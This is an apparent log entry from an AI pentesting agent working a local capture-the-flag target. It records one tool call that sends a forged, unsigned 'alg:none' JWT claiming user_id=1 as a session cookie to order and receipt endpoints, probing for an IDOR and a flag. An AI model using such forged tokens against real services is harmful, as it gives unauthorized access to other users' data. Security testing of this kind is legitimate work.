# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 构造alg:none的JWT(user_id=1)并访问/orders与receipt端点验证IDOR

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 检查伪造JWT是否绕过签名验证并返回其他用户订单数据或flag","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32782","concurrent":3,"headers":"Cookie: session=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyX2lkIjoxfQ.","max-body-size":8192,"method":"GET","paths":"/orders\n/orders_archive\n/order/300123/receipt\n/order/300481/receipt","redirect-times":0,"timeout":10},"human_readable_thought":"构造alg:none的JWT(user_id=1)并访问/orders与receipt端点验证IDOR","identifier":"fuzz_jwt_user_id_idor","next_movements":[{"id":"fuzz_jwt_user_id","op":"done"}]}
```

